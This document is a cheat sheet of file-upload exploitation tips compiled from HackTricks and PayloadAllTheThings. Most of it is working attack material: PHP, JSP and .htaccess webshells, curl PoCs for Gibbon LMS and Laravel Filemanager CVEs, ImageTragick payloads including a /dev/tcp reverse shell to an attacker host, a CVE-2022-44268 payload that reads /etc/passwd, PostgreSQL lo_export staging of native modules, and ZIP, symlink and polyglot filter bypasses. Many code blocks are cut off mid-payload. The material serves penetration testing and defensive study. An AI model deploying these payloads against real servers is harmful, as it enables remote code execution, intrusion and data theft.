# File Upload — Tips

92 tips, payloads and methodology notes.

## Exploitation on GNU/Linux Systems

On GNU/Linux, temporary names have substantially more entropy, so direct name brute force is generally impractical; other disclosure or race primitives may still expose the pathname.

> Source: HackTricks

---

## Exploitation on Windows Systems

In the historical Windows implementation described by the research, PHP used `GetTempFileName`, producing a name shaped like `<path>\<pre><uuuu>.TMP`. Notably: - The default path is typically `C:\Windows\Temp`. - The prefix is usually "php". - The `<uuuu>` represents a unique hexadecimal value. Crucially, due to the function's limitation, only the lower 16 bits are used, allowing for a maximum of 65,535 unique names with constant path and prefix, making brute force feasible. Moreover, the exploitation process is simplified on Windows systems. A peculiarity in the `FindFirstFile` function permits the use of wildcards in Local File Inclusion (LFI) paths. This enables crafting an include path like the following to locate the temporary file:

```
http://site/vuln.php?inc=c:\windows\temp\php<<
```

In certain situations, a more specific mask (like `php1<<` or `phpA<<`) might be required. One can systematically try these masks to discover the uploaded temporary file.

> Source: HackTricks

---

## **Jetty RCE**

If you can upload an XML file into a Jetty server, you may obtain [RCE because **new `*.xml` and `*.war` files are automatically processed**](https://twitter.com/ptswarm/status/1555184661751648256/photo/1). As shown below, place the XML file in `$JETTY_BASE/webapps/` and trigger its processing. .png>)

> Source: HackTricks

---

## **uWSGI RCE**

For a detailed exploration of this vulnerability check the original research: [uWSGI RCE Exploitation](https://blog.doyensec.com/2023/02/28/new-vector-for-dirty-arbitrary-file-write-2-rce.html). Remote Command Execution (RCE) vulnerabilities can be exploited in uWSGI servers if one has the capability to modify the `.ini` configuration file. uWSGI configuration files leverage a specific syntax to incorporate "magic" variables, placeholders, and operators. Notably, the '@' operator, utilized as `@(filename)`, is designed to include the contents of a file. Among the various supported schemes in uWSGI, the "exec" scheme is particularly potent, allowing the reading of data from a process's standard output. This feature can be manipulated for nefarious purposes such as Remote Command Execution or Arbitrary File Write/Read when a `.ini` configuration file is processed. Consider the following example of a harmful `uwsgi.ini` file, showcasing various schemes: ```ini [uwsgi] ; read from a symbol foo = @(sym://uwsgi_funny_function) ; read from binary appended data bar = @(data://[REDACTED]) ; read from http test = @(http://[REDACTED]) ; read from a file descriptor content = …
```

> Source: HackTricks

---

## Gibbon LMS arbitrary file write to pre-auth RCE (CVE-2023-45878)

Unauthenticated endpoint in Gibbon LMS allows arbitrary file write inside the web root, leading to pre-auth RCE by dropping a PHP file. Vulnerable versions: up to and including 25.0.01. - Endpoint: `/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php` - Method: POST - Required params: - `img`: data-URI-like string: `[mime];[name],[base64]` (server ignores type/name, base64-decodes the tail) - `path`: destination filename relative to Gibbon install dir (e.g., `poc.php` or `0xdf.php`) - `gibbonPersonID`: any non-empty value is accepted (e.g., `0000000001`) Minimal PoC to write and read back a file: ```bash # Prepare test payload printf '0xdf was here!' | base64 # => MHhkZiB3YXMgaGVyZSEK # Write poc.php via unauth POST curl http://target/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php \ -d 'img=image/png;test,MHhkZiB3YXMgaGVyZSEK&path=poc.php&gibbonPersonID=0000000001' # Verify write curl http://target/Gibbon-LMS/poc.php ``` Drop a minimal webshell and execute commands: ```bash # '<?php system($_GET["cmd"]); ?>' base64 # PD9waHAgIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg== curl http://target/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php \ -d …
```

> Source: HackTricks

---

## **wget File Upload/SSRF Trick**

Sometimes a server uses **`wget`** to **download a user-supplied URL** while checking the apparent filename extension against an allow-list. This check may be bypassed.\ Linux filenames are generally limited to **255 bytes**, while affected `wget` behavior truncates the local filename to **236 characters**. A remote name such as `"A"*232+".php"+".gif"` passes an allow-list that accepts `.gif`, but truncation can leave the local name ending in `.php`. ```bash #Create file and HTTP server echo "SOMETHING" > $(python -c 'print("A"*(236-4)+".php"+".gif")') python3 -m http.server 9080 ``` ```bash #Download the file wget 127.0.0.1:9080/$(python -c 'print("A"*(236-4)+".php"+".gif")') The name is too long, 240 chars total. Trying to shorten... New name is AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.php. --2020-06-13 03:14:06-- …
```

> Source: HackTricks

---

## Axis2 SOAP uploadFile traversal to Tomcat webroot (JSP drop)

Axis2-based upload services sometimes expose an `uploadFile` SOAP action that takes three attacker-controlled fields: `jobDirectory` (destination directory), `archiveName` (filename), and `dataHandler` (base64 file content). If `jobDirectory` is not canonicalized, you get arbitrary file write via path traversal and can land a JSP in Tomcat’s webapps. Minimal request outline (default creds often work: `admin` / `trubiquity`):

```http
POST /services/WsPortalV6UpDwAxis2Impl HTTP/1.1 Host: 127.0.0.1 Content-Type: text/xml <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:updw="http://updw.webservice.ddxPortalV6.ddxv6.procaess.com"> <soapenv:Body> <updw:uploadFile> <updw:login>admin</updw:login> <updw:password>trubiquity</updw:password> <updw:archiveName>shell.jsp</updw:archiveName> <updw:jobDirectory>/../../../../opt/TRUfusion/web/tomcat/webapps/trufusionPortal/jsp/</updw:jobDirectory> <updw:dataHandler>PD8lQCBwYWdlIGltcG9ydD0iamF2YS5pby4qIjsgc3lzdGVtKHJlcXVlc3QuZ2V0UGFyYW1ldGVyKCJjbWQiKSk7Pz4=</updw:dataHandler> </updw:uploadFile> </soapenv:Body> </soapenv:Envelope>
```

- Bindings are often localhost-only; pair with a full-read SSRF (absolute-URL …

> Source: HackTricks

---

## Escaping upload directory via NTFS junctions (Windows)

(For this attack you will need local access to the Windows machine) When uploads are stored under per-user subfolders on Windows (e.g., C:\Windows\Tasks\Uploads\<id>\) and you control creation/deletion of that subfolder, you can replace it with a directory junction pointing to a sensitive location (e.g., the webroot). Subsequent uploads will be written into the target path, enabling code execution if the target interprets server‑side code. Example flow to redirect uploads into XAMPP webroot:

```cmd
:: 1) Upload once to learn/confirm your per-user folder name (e.g., md5 of form fields) :: Observe it on disk: C:\Windows\Tasks\Uploads\33d81ad509ef34a2635903babb285882 :: 2) Remove the created folder and create a junction to webroot rmdir C:\Windows\Tasks\Uploads\33d81ad509ef34a2635903babb285882 cmd /c mklink /J C:\Windows\Tasks\Uploads\33d81ad509ef34a2635903babb285882 C:\xampp\htdocs :: 3) Re-upload your payload; it lands under C:\xampp\htdocs :: Minimal PHP webshell for testing :: <?php echo shell_exec($_REQUEST['cmd']); ?> :: 4) Trigger curl "http://TARGET/shell.php?cmd=whoami"
```

Notes - mklink /J creates an NTFS directory junction (reparse point). The web server’s account must …

> Source: HackTricks

---

## GZIP-compressed body upload + path traversal in destination param → JSP webshell RCE (Tomcat)

Some upload/ingest handlers write the raw request body to a filesystem path that is constructed from user-controlled query parameters. If the handler also supports Content-Encoding: gzip and fails to canonicalize/validate the destination path, you can combine directory traversal with a gzipped payload to write arbitrary bytes into a web-served directory and obtain RCE (e.g., drop a JSP under Tomcat’s webapps). Generic exploitation flow: - Prepare your server-side payload (e.g., minimal JSP webshell) and gzip-compress the bytes. - Send a POST where a path parameter (e.g., token) contains traversal escaping the intended folder, and file indicates the filename to persist. Set Content-Type: application/octet-stream and Content-Encoding: gzip; the body is the compressed payload. - Browse to the written file to trigger execution. Illustrative request:

```http
POST /fileupload?token=..%2f..%2f..%2f..%2fopt%2ftomcat%2fwebapps%2fROOT%2Fjsp%2F&file=shell.jsp HTTP/1.1 Host: target Content-Type: application/octet-stream Content-Encoding: gzip Content-Length: <len> <gzip-compressed-bytes-of-your-jsp>
```

Then trigger:

```http
GET /jsp/shell.jsp?cmd=id HTTP/1.1 Host: target
```

Notes - Target …

> Source: HackTricks

---

## File Upload General Methodology

Other useful extensions: - **PHP**: _.php_, _.php2_, _.php3_, ._php4_, ._php5_, ._php6_, ._php7_, .phps, ._pht_, ._phtm, .phtml_, ._pgif_, _.shtml, .htaccess, .phar, .inc, .hphp, .ctp, .module_ - **Working in PHPv8**: _.php_, _.php4_, _.php5_, _.phtml_, _.module_, _.inc_, _.hphp_, _.ctp_ - **ASP**: _.asp, .aspx, .config, .ashx, .asmx, .aspq, .axd, .cshtm, .cshtml, .rem, .soap, .vbhtm, .vbhtml, .asa, .cer, .shtml_ - **Jsp:** _.jsp, .jspx, .jsw, .jsv, .jspf, .wss, .do, .action_ - **Coldfusion:** _.cfm, .cfml, .cfc, .dbm_ - **Flash**: _.swf_ - **Perl**: _.pl, .cgi_ - **Erlang Yaws Web Server**: _.yaws_

> Source: HackTricks

---

## Malformed upload `Content-Type` to stored XSS

Do not test only valid MIME values. Try malformed part headers such as `Content-Type: image`, `Content-Type: image/`, and `Content-Type: image//svg+xml`. A vulnerable chain appears when the upload validator cannot parse the value but still stores it as object metadata. If the storage backend later returns that same header, a browser can ignore it and sniff an HTML body. This can turn an unknown or extensionless upload into stored XSS on the file-serving origin.

```http
Content-Disposition: form-data; name="file"; filename="poc.unknown" Content-Type: image/ <!doctype html><script>alert(document.domain)</script>
```

After uploading, request the final object URL directly and inspect the **response** headers. Test both the application URL and any storage or CDN URL because each layer may rewrite metadata differently. The interesting case is an inline response on a trusted origin with the malformed `Content-Type` preserved and without `X-Content-Type-Options: nosniff`. Also test whether `Content-Disposition: attachment` is missing. For defense, validate media-type syntax, derive the download type server-side, force risky files to download, and serve user content from a separate origin.

> Source: HackTricks

---

## UniSharp Laravel Filemanager pre-2.9.1 (.php. trailing dot) – CVE-2024-21546

Some upload handlers trim or normalize trailing dot characters from the saved filename. In UniSharp’s Laravel Filemanager (unisharp/laravel-filemanager) versions before 2.9.1, you can bypass extension validation by: - Using a valid image MIME and magic header (e.g., PNG’s `\x89PNG\r\n\x1a\n`). - Naming the uploaded file with a PHP extension followed by a dot, e.g., `shell.php.`. - The server strips the trailing dot and persists `shell.php`, which will execute if it’s placed in a web-served directory (default public storage like `/storage/files/`). Minimal PoC (Burp Repeater):

```http
POST /profile/avatar HTTP/1.1 Host: target Content-Type: multipart/form-data; boundary=----WebKitFormBoundary ------WebKitFormBoundary Content-Disposition: form-data; name="upload"; filename="0xdf.php." Content-Type: image/png \x89PNG\r\n\x1a\n<?php system($_GET['cmd']??'id'); ?> ------WebKitFormBoundary--
```

Then hit the saved path (typical in Laravel + LFM):

```
GET /storage/files/0xdf.php?cmd=id
```

> Source: HackTricks

---

## Special extension tricks

If you are trying to upload files to a **PHP server**, [take a look at the **.htaccess** trick to execute code](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html#code-execution).\ If you are trying to upload files to an **ASP server**, [take a look at the **.config** trick to execute code](../../network-services-pentesting/pentesting-web/iis-internet-information-services.md#execute-config-files). The `.phar` files are like the `.jar` for java, but for php, and can be **used like a php file** (executing it with php, or including it inside a script...) The `.inc` extension is sometimes used for php files that are only used to **import files**, so, at some point, someone could have allow **this extension to be executed**.

> Source: HackTricks

---

## Polyglot Files

Polyglot files serve as a unique tool in cybersecurity, acting as chameleons that can validly exist in multiple file formats simultaneously. An intriguing example is a [GIFAR](https://en.wikipedia.org/wiki/Gifar), a hybrid that functions both as a GIF and a RAR archive. Such files aren't limited to this pairing; combinations like GIF and JS or PPT and JS are also feasible. The core utility of polyglot files lies in their capacity to circumvent security measures that screen files based on type. Common practice in various applications entails permitting only certain file types for upload—like JPEG, GIF, or DOC—to mitigate the risk posed by potentially harmful formats (e.g., JS, PHP, or Phar files). However, a polyglot, by conforming to the structural criteria of multiple file types, can stealthily bypass these restrictions. Despite their adaptability, polyglots do encounter limitations. For instance, while a polyglot might simultaneously embody a PHAR file (PHp ARchive) and a JPEG, the success of its upload might hinge on the platform's file extension policies. If the system is stringent about allowable extensions, the mere structural duality of a polyglot may not suffice to …

> Source: HackTricks

---

## Content-Type confusion to arbitrary file read

Some upload handlers **trust the parsed request body** (e.g., `context.getBodyData().files`) and later **copy the file from `file.filepath`** without first enforcing `Content-Type: multipart/form-data`. If the server accepts `application/json`, you can supply a fake `files` object pointing `filepath` to **any local path**, turning the upload flow into an arbitrary file read primitive. Example POST against a form workflow returning the uploaded binary in the HTTP response:

```http
POST /form/vulnerable-form HTTP/1.1 Host: target Content-Type: application/json { "files": { "document": { "filepath": "/proc/self/environ", "mimetype": "image/png", "originalFilename": "x.png" } } }
```

Backend copies `file.filepath`, so the response returns that path’s content. Common chain: read `/proc/self/environ` to learn `$HOME`, then `$HOME/.n8n/config` for keys and `$HOME/.n8n/database.sqlite` for user identifiers.

> Source: HackTricks

---

## Detection / hardening notes

- Flag files whose first bytes claim `MATLAB 5.0` but whose bytes `124-127` carry a **MAT 7.3** version/endian tag. - Re-identify MIME types **server-side after upload**, not only from pre-upload metadata. - Bind signed processing options to the specific blob/object they are meant for. - For libvips-backed processing of untrusted uploads, block operations marked untrusted (for example via `Vips.block_untrusted(true)`).

> Source: HackTricks

---

## From file read to signed-operation abuse

Once you can read application secrets, validate candidate signing material against a genuine signed value from the app (for Rails, a real signed blob/token is ideal). If the image-processing pipeline later applies attacker-influenced transformation names with dynamic dispatch such as `public_send(name, *argument)`, recovered signing authority may become RCE. Example JSON-compatible transformation shapes:

```json
{"send":["spawn","/bin/sh","-c","id"]} {"send":["eval","File.write('/tmp/kr2s', %x{id})"]}
```

Even if the HTTP response returns `500`, the payload may already have executed while the processing chain was being built.

> Source: HackTricks

---

## Ruby on Rails Active Storage + libvips parser confusion → arbitrary file read

A useful upload pattern to test is: **the application stores an attacker-controlled MIME type before inspecting bytes, then a later image-processing step trusts that metadata and lets a backend parser sniff the real format**. In **Rails Active Storage direct uploads**, the blob record can be created with attacker-controlled `content_type` **before** the file is inspected. If later code only checks whether the stored type is inside the image allowlist (for example `image/png`), a non-image file can still reach the variant/analyzer pipeline. Useful checks: - **Pre-upload metadata trust:** Can you create the upload/blob/database record first and persist `content_type=image/png` (or another transformable type) without server-side MIME re-identification? - **Independently signed processing tokens:** If the app verifies a blob/object identifier and a processing token separately, test whether a legitimate token from one object can be replayed against a malicious upload. - **Backend parser disagreement:** Compare the outer file sniffer with the deeper parser. A short magic-byte check in layer 1 plus version/offset-based parsing in layer 2 is a strong **polyglot/parser-confusion** …

> Source: HackTricks

---

## Upload valid JSONs like if it was PDF

How to avoid file type detections by uploading a valid JSON file even if not allowed by faking a PDF file (techniques from **[this blog post](https://blog.doyensec.com/2025/01/09/cspt-file-upload.html)**): - **`mmmagic` library**: As long as the `%PDF` magic bytes are in the first 1024 bytes it’s valid (get example from post) - **`pdflib` library**: Add a fake PDF format inside a filed of the JSON so the library thinks it’s a pdf (get example from post) - **`file` binary**: It can read up to 1048576 bytes from a file. Just create a JSON bigger than that so it cannot parse the content as a json and then inside the JSON put the initial part of a real PDF and it’ll think it’s a PDF

> Source: HackTricks

---

## Corrupting upload indices with snprintf quirks (historical)

Some legacy upload handlers that use `snprintf()` or similar to build multi-file arrays from a single-file upload can be tricked into forging the `_FILES` structure. Due to inconsistencies and truncation in `snprintf()` behavior, a carefully crafted single upload can appear as multiple indexed files on the server side, confusing logic that assumes a strict shape (e.g., treating it as a multi-file upload and taking unsafe branches). While niche today, this “index corruption” pattern occasionally resurfaces in CTFs and older codebases.

> Source: HackTricks

---

## Zip/Tar File Automatically decompressed Upload

If you can upload a ZIP that is going to be decompressed inside the server, you can do 2 things:

> Source: HackTricks

---

## Stacked/concatenated ZIPs (parser disagreement)

Concatenating two valid ZIP files produces a blob where different parsers focus on different EOCD records. Many tools locate the last End Of Central Directory (EOCD), while some libraries (e.g., ZipArchive in specific workflows) may parse the first archive they find. If validation enumerates the first archive and extraction uses another tool that honors the last EOCD, a benign archive can pass checks while a malicious one gets extracted. PoC:

```bash
# Build two separate archives printf test > t1; printf test2 > t2 zip zip1.zip t1; zip zip2.zip t2 # Stack them cat zip1.zip zip2.zip > combo.zip # Different views unzip -l combo.zip # warns about extra bytes; often lists entries from the last archive php -r '$z=new ZipArchive; $z->open("combo.zip"); for($i=0;$i<$z->numFiles;$i++) echo $z->getNameIndex($i),"\n";'
```

Abuse pattern - Create a benign archive (allowed type, e.g., a PDF) and a second archive containing a blocked extension (e.g., `shell.php`). - Concatenate them: `cat benign.zip evil.zip > combined.zip`. - If the server validates with one parser (sees benign.zip) but extracts with another (processes evil.zip), the blocked file lands in the extraction path.

> Source: HackTricks

---

## Symlink

Upload a link containing soft links to other files, then, accessing the decompressed files you will access the linked files:

```
ln -s ../../../index.php symindex.txt zip --symlinks test.zip symindex.txt tar -cvf test.tar symindex.txt
```

> Source: HackTricks

---

## ZIP NUL-byte filename smuggling (PHP ZipArchive confusion)

When a backend validates ZIP entries using PHP’s ZipArchive but extraction writes to the filesystem using raw names, you can smuggle a disallowed extension by inserting a NUL (0x00) into the filename fields. ZipArchive treats the entry name as a C‑string and truncates at the first NUL; the filesystem writes the full name, dropping everything after the NUL. High-level flow: - Prepare a legitimate container file (e.g., a valid PDF) that embeds a tiny PHP stub in a stream so the magic/MIME stays a PDF. - Name it like `shell.php..pdf`, zip it, then hex‑edit the ZIP local header and central directory filename to replace the first `.` after `.php` with `0x00`, resulting in `shell.php\x00.pdf`. - Validators that rely on ZipArchive will “see” `shell.php .pdf` and allow it; the extractor writes `shell.php` to disk, leading to RCE if the upload folder is executable. Minimal PoC steps: ```bash # 1) Build a polyglot PDF containing a tiny webshell (still a valid PDF) printf '%s' "%PDF-1.3\n1 0 obj<<>>stream\n<?php system($_REQUEST["cmd"]); ?>\nendstream\nendobj\n%%EOF" > embedded.pdf # 2) Trick name and zip cp embedded.pdf shell.php..pdf zip null.zip shell.php..pdf # 3) Hex-edit both the local …
```

> Source: HackTricks

---

## Limitations

- Since **PostgreSQL 9.0**, large objects have an owner and ACLs. `SELECT` on the large object allows reading it, and `UPDATE` allows writing or truncating it. - Enumerating large objects is usually done via `pg_largeobject_metadata`; modern versions do not keep `pg_largeobject` world-readable like older releases did. - `lo_import` and `lo_export` access the **server** file system as the PostgreSQL OS user, so by default they are restricted to superusers. If a lower-privileged role has them granted, that is often close to arbitrary file read/write as `postgres`. - If `lo_compat_privileges` is enabled, the post-9.0 large-object privilege checks are disabled for compatibility, which can re-open legacy read/write behavior on misconfigured targets.

> Source: HackTricks

---

## PostgreSQL Large Objects

PostgreSQL offers a structure known as **large objects**, accessible via the `pg_largeobject` table, designed for storing large data types, such as images or PDF documents. This approach is advantageous over the `COPY TO` function as it enables the **exportation of data back to the file system**, ensuring an exact replica of the original file is maintained. This primitive is commonly chained with [RCE with PostgreSQL Extensions](rce-with-postgresql-extensions.md) or server-side configuration overwrites once `lo_export` is available.

> Source: HackTricks

---

## Server-side SQL functions vs. client-side commands

Do not confuse `SELECT lo_import(...)` / `SELECT lo_export(...)` with psql's `\lo_import` / `\lo_export` meta-commands. The SQL functions access paths on the **database server** as the PostgreSQL service account; the backslash commands transfer files on the **psql client** through libpq. Therefore, only the SQL form provides the server-side file-write primitive needed by an SQL injection.

```sql
SELECT lo_export(173454, '/tmp/payload.so'); -- Database server filesystem \lo_export 173454 ./payload.so -- psql client filesystem
```

For **storing a complete file** within this table, an object must be created in the `pg_largeobject` table (identified by a LOID), followed by the insertion of data chunks, each one internal page in size. On standard builds these chunks are 2KB and must be complete except for the last one, otherwise direct row insertion produces zero-filled gaps in the exported file. When **writing rows directly into `pg_largeobject`**, keep in mind that the page size is `LOBLKSIZE` (`BLCKSZ/4`, normally 2048 bytes). Therefore, every `pageno` chunk should be exactly one `LOBLKSIZE` except the last one. If you use `lo_from_bytea` or `lo_put` instead, PostgreSQL will split …

> Source: HackTricks

---

## Pre-flight checks

Before sending hundreds of chunks, confirm the effective role, transaction mode, and the exact overloaded function privilege. A role can have `EXECUTE` on `lo_export(oid,text)` without being a database superuser, and PostgreSQL warns that such a grant is effectively server-file access.

```sql
SELECT current_user, (SELECT rolsuper FROM pg_roles WHERE rolname = current_user) AS is_superuser, current_setting('transaction_read_only')::boolean AS is_read_only, has_function_privilege( current_user, 'pg_catalog.lo_export(oid,text)', 'EXECUTE' ) AS can_call_lo_export; SELECT oid, lomowner::regrole, lomacl FROM pg_largeobject_metadata WHERE oid = 173454;
```

Function-level `EXECUTE` and object-level rights are separate checks: reading an existing LO needs `SELECT`, writing it needs `UPDATE`, and unlinking it requires ownership or superuser. A newly created object is owned by the role that created it.

> Source: HackTricks

---

## Request, rollback, and retry behavior

Large-object catalog changes participate in the surrounding SQL transaction. Consequently, a `lo_create` or `lo_put` executed through an error-based payload disappears if the application later rolls the request back. Make every staging expression return a valid, type-compatible value and ensure it is actually evaluated; split the upload over successful requests when necessary. In contrast, `lo_export` writes an external operating-system file, so a later database rollback cannot restore a file that was truncated or replaced—test the chain against a disposable path first. Retries are safe at a previously written offset because `lo_put` overwrites bytes, but it does **not shrink** an existing object. If an earlier payload was longer, reuse can leave a stale tail in the exported file; `lo_unlink` and recreate the LO before a fresh upload.

> Source: HackTricks

---

## Sparse overwrites / patching specific offsets

`pg_largeobject` supports **sparse storage**: missing pages are interpreted as zeroes when the object is read back. Therefore, `lo_put` is also useful to patch only selected offsets instead of rebuilding the whole object.

```sql
-- Patch bytes at offset 0x1000 SELECT lo_put(173454, 4096, decode('<PATCHED_HEX>', 'hex'));
```

This is handy when tweaking only a PE/ELF header, a config file, or a previously imported file before exporting it back to disk.

> Source: HackTricks

---

## Using `lo_creat` & Base64

To store binary data, a LOID is first created:

```sql
SELECT lo_creat(-1); -- Creates a new, empty large object SELECT lo_create(173454); -- Attempts to create a large object with a specific OID
```

In situations requiring precise control, such as exploiting a Blind SQL Injection, `lo_create` is preferred for specifying a fixed LOID. Data chunks can then be inserted as follows:

```sql
INSERT INTO pg_largeobject (loid, pageno, data) VALUES (173454, 0, decode('<B64 chunk1>', 'base64')); INSERT INTO pg_largeobject (loid, pageno, data) VALUES (173454, 1, decode('<B64 chunk2>', 'base64'));
```

To export and potentially delete the large object after use:

```sql
SELECT lo_export(173454, '/tmp/your_file'); -- Path must be writable by the PostgreSQL OS user SELECT lo_unlink(173454); -- Deletes the specified large object
```

> Source: HackTricks

---

## Using `lo_from_bytea`, `lo_put` & `lo_get`

For modern SQLi exploitation, these functions are often more comfortable than manually inserting rows into `pg_largeobject`, especially if the sink only allows **function calls inside a `SELECT` expression**. ```sql SELECT lo_from_bytea(173454, decode('<FULL_FILE_HEX>', 'hex')); -- Fixed OID SELECT lo_from_bytea(0, decode('<FULL_FILE_HEX>', 'hex')); -- Let PostgreSQL choose the OID SELECT lo_put(173454, 0, decode('<HEX chunk 0>', 'hex')); SELECT lo_put(173454, 2048, decode('<HEX chunk 1>', 'hex')); SELECT encode(lo_get(173454, 0, 32), 'hex'); SELECT lo_export(173454, '/tmp/payload.so'); ``` Useful notes: - `lo_put` uses **byte offsets**, not `pageno`. - `lo_from_bytea` and `lo_put` split the data into the internal 2KB pages automatically. - This makes them more practical than direct `INSERT`/`UPDATE` against `pg_largeobject` when automating large uploads. - Recent PostgreSQL SQLi research used this exact `lo_create`/`lo_put`/`lo_export` pattern to stage native modules and config-file rewrites without relying on stacked queries. If the injection only accepts a **scalar `SELECT` slot**, wrap the side effect in a nested subquery so the payload still parses: ```sql (SELECT 1 FROM …
```

> Source: HackTricks

---

## Using `lo_import` & Hex

The `lo_import` function can be utilized to create and specify a LOID for a large object:

```sql
select lo_import('/path/to/file'); select lo_import('/path/to/file', 173454);
```

In exploitation this is useful when you can already read a file from the **server file system**, want to clone it into a large object, patch it inside the database, and then export it back later. Following object creation, data is inserted per page, ensuring each chunk does not exceed 2KB:

```sql
update pg_largeobject set data=decode('<HEX>', 'hex') where loid=173454 and pageno=0; update pg_largeobject set data=decode('<HEX>', 'hex') where loid=173454 and pageno=1;
```

To complete the process, the data is exported and the large object is deleted:

```sql
select lo_export(173454, '/path/to/your_file'); select lo_unlink(173454); -- Deletes the specified large object
```

> Source: HackTricks

---

## .htaccess

Uploading an .htaccess file to override Apache rule and execute PHP. "Hackers can also use “.htaccess” file tricks to upload a malicious file with any extension and execute it. For a simple example, imagine uploading to the vulnerable server an .htaccess file that has AddType application/x-httpd-php .htaccess configuration and also contains PHP shellcode. Because of the malicious .htaccess file, the web server considers the .htaccess file as an executable php file and executes its malicious PHP shellcode. One thing to note: .htaccess configurations are applicable only for the same directory and sub-directories where the .htaccess file is uploaded."

> Source: PayloadAllTheThings

---

## AddType Directive

Upload an .htaccess with : `AddType application/x-httpd-php .rce` Then upload any file with `.rce` extension.

> Source: PayloadAllTheThings

---

## Polyglot .htaccess

If the `exif_imagetype` function is used on the server side to determine the image type, create a `.htaccess/image` polyglot. [Supported image types](http://php.net/manual/en/function.exif-imagetype.php#refsect1-function.exif-imagetype-constants) include [X BitMap (XBM)](https://en.wikipedia.org/wiki/X_BitMap) and [WBMP](https://en.wikipedia.org/wiki/Wireless_Application_Protocol_Bitmap_Format). In `.htaccess` ignoring lines starting with `\x00` and `#`, you can use these scripts for generate a valid `.htaccess/image` polyglot. * Create valid `.htaccess/xbm` image

```python
width = 50 height = 50 payload = '# .htaccess file' with open('.htaccess', 'w') as htaccess: htaccess.write('#define test_width %d\n' % (width, )) htaccess.write('#define test_height %d\n' % (height, )) htaccess.write(payload)
```

* Create valid `.htaccess/wbmp` image

```python
type_header = b'\x00' fixed_header = b'\x00' width = b'50' height = b'50' payload = b'# .htaccess file' with open('.htaccess', 'wb') as htaccess: htaccess.write(type_header + fixed_header + width + height) htaccess.write(b'\n') htaccess.write(payload)
```

> Source: PayloadAllTheThings

---

## Self Contained .htaccess

```python
# Self contained .htaccess web shell - Part of the htshell project # Written by Wireghoul - http://www.justanotherhacker.com # Override default deny rule to make .htaccess file accessible over web <Files ~ "^\.ht"> Order allow,deny Allow from all </Files> # Make .htaccess file be interpreted as php file. This occur after apache has interpreted # the apache directives from the .htaccess file AddType application/x-httpd-php .htaccess
```

```php
###### SHELL ###### <?php echo "\n";passthru($_GET['c']." 2>&1"); ?>
```

> Source: PayloadAllTheThings

---

## Upload Insecure Files

> Uploaded files may pose a significant risk if not handled correctly. A remote attacker could send a multipart/form-data POST request with a specially-crafted filename or mime type and execute arbitrary code.

> Source: PayloadAllTheThings

---

## CVE-2016–3714 - ImageTragik

Upload this content with an image extension to exploit the vulnerability (ImageMagick , 7.0.1-1) * ImageTragik - example #1

```powershell
push graphic-context viewbox 0 0 640 480 fill 'url(https://127.0.0.1/test.jpg"|bash -i >& /dev/tcp/attacker-ip/attacker-port 0>&1|touch "hello)' pop graphic-context
```

* ImageTragik - example #3

```powershell
%!PS userdict /setpagedevice undef save legal { null restore } stopped { pop } if { legal } stopped { pop } if restore mark /OutputFile (%pipe%id) currentdevice putdeviceprops
```

The vulnerability can be triggered by using the `convert` command.

```ps1
convert shellexec.jpeg whatever.gif
```

> Source: PayloadAllTheThings

---

## CVE-2022-44268

CVE-2022-44268 is an information disclosure vulnerability identified in ImageMagick. An attacker can exploit this by crafting a malicious image file that, when processed by ImageMagick, can disclose information from the local filesystem of the server running the vulnerable version of the software. * Generate the payload

```ps1
apt-get install pngcrush imagemagick exiftool exiv2 -y pngcrush -text a "profile" "/etc/passwd" exploit.png
```

* Trigger the exploit by uploading the file. The backend might use something like `convert pngout.png pngconverted.png` * Download the converted picture and inspect its content with: `identify -verbose pngconverted.png` * Convert the exfiltrated data: `python3 -c 'print(bytes.fromhex("HEX_FROM_FILE").decode("utf-8"))'` More payloads in the folder `Picture ImageMagick/`.

> Source: PayloadAllTheThings

---

## Apache: .htaccess

The `AddType` directive in an `.htaccess` file is used to specify the MIME (Multipurpose Internet Mail Extensions) type for different file extensions on an Apache HTTP Server. This directive helps the server understand how to handle different types of files and what content type to associate with them when serving them to clients (such as web browsers). Here is the basic syntax of the AddType directive:

```ps1
AddType mime-type extension [extension ...]
```

Exploit `AddType` directive by uploading an .htaccess file with the following content.

```ps1
AddType application/x-httpd-php .rce
```

Then upload any file with `.rce` extension.

> Source: PayloadAllTheThings

---

## Dependency Manager

Alternatively you may be able to upload a JSON file with a custom scripts, try to overwrite a dependency manager configuration file. * package.json

```js
"scripts": { "prepare" : "/bin/touch /tmp/pwned.txt" }
```

* composer.json

```js
"scripts": { "pre-command-run" : [ "/bin/touch /tmp/pwned.txt" ] }
```

> Source: PayloadAllTheThings

---

## Python Path File

When a `.pth` file is placed in a directory like `site-packages` or `dist-packages`, Python's `site` initialization logic processes it during interpreter startup. > An executable line in a .pth file is run at every Python startup, regardless of whether a particular module is actually going to be used. - [Site-specific configuration hook](https://docs.python.org/3/library/site.html) Dropping a malicious `.pth` file into a globally loaded package directory can give an attacker repeated code execution without modifying the target application's source code. Any Python program that starts in that environment may trigger the payload. Default locations for globally loaded package directories can be extracted using `python3 -m site`. Typical locations include: ```py /usr/lib/pythonX.Y/site-packages/ /usr/local/lib/pythonX.Y/dist-packages/ # home location /root /home/$USER ``` Example of malicious use, this will create a reverse shell that will connect back to the attacker's machine every time a Python process starts in that environment.: ```bash echo 'import …
```

> Source: PayloadAllTheThings

---

## WSGI: uwsgi.ini

… uWSGI configuration files can include “magic” variables, placeholders and operators defined with a precise syntax. The ‘@’ operator in particular is used in the form of @(filename) to include the contents of a file. Many uWSGI schemes are supported, including “exec” - useful to read from a process’s standard output. These operators can be weaponized for Remote Command Execution or Arbitrary File Write/Read when a .ini configuration file is parsed: Example of a malicious `uwsgi.ini` file:

```ini
